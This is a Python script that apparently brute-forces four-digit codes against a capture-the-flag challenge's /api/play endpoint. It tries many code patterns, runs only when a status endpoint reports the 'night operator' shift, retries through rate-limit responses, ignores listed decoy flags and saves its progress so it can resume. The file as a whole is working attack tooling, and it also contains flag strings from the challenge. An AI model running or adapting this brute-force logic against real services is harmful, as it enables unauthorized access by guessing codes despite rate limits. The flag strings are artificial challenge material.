import requests, urllib3, time, sys
urllib3.disable_warnings()
BASE="https://dead-air-1380c88a7cf6.136-85-90-197.sslip.io"
DECOYS={"AICA{f4c70ry_d3f4ul75_0p3n_0nly_7h3_b4773ry_c0v3r}",
        "AICA{bl00p3r_r33l_574rr1ng_y0u_4nd_4_d3bu6_h34d3r}",
        "AICA{7h15_15_0nly_4_7357_c4rd_pl3453_574nd_by}"}
s=requests.Session(); s.verify=False
last_shift=None; last_check=0
def is_night(min_interval=10.0):
    global last_shift,last_check
    now=time.time()
    if now-last_check < min_interval and last_shift is not None:
        return last_shift=="night operator"
    last_check=now
    try:
        j=s.get(BASE+"/api/status",timeout=8).json(); last_shift=j.get("shift")
    except Exception: pass
    return last_shift=="night operator"
def play(code):
    for _ in range(6):
        try: r=s.post(BASE+"/api/play",json={"code":code},timeout=8)
        except Exception: time.sleep(0.25); continue
        if r.status_code==429: time.sleep(0.2); continue
        try: return r.json()
        except Exception: return {}
    return {}
PATTERNS=[
 ("CH3-{}-RESET",4,0,9999),
 ("CH3-{}",4,0,9999),
 ("{}",4,0,9999),
 ("CH3{}",4,0,9999),
 ("{}-RESET",4,0,9999),
 ("CH3-{}-PLAY",4,0,9999),
 ("CH3_{}",4,0,9999),
 ("TAPE{}",4,0,9999),
]
state_file="night_brute_state.txt"
try: done=set(open(state_file).read().split())
except Exception: done=set()
try: start_i=int(open("night_brute_idx.txt").read())
except Exception: start_i=0
for pat,w,lo,hi in PATTERNS:
    key=f"{pat}|{lo}-{hi}"
    if key in done: continue
    print(f"[nightbrute] {pat} {lo}..{hi} from {start_i}",flush=True)
    i=max(lo,start_i)
    while i<=hi:
        if not is_night():
            time.sleep(10); continue
        code=pat.format(str(i).zfill(w))
        j=play(code)
        tape=j.get("tape") if j else None; scr=j.get("screen") if j else None
        if j and ((tape and tape not in DECOYS) or (scr not in (None,"NO SIGNAL","FACTORY RESET","BLOOPER REEL","TRACKING ERROR"))):
            print(f"[+] HIT {code!r} -> {j}",flush=True)
            print(f"[+] FLAG: {j.get('tape')}",flush=True)
            open("night_hit.txt","w").write(code+"\n"+str(j))
            sys.exit(0)
        i+=1
        if i%200==0:
            print(f"  {pat} progress {i}/{hi}",flush=True)
            open("night_brute_idx.txt","w").write(str(i))
            open(state_file,"w").write("\n".join(sorted(done)))
        time.sleep(0.07)
    done.add(key); open(state_file,"w").write("\n".join(sorted(done))); open("night_brute_idx.txt","w").write("0")
    print(f"[nightbrute] finished {pat}",flush=True)
print("all patterns done",flush=True)
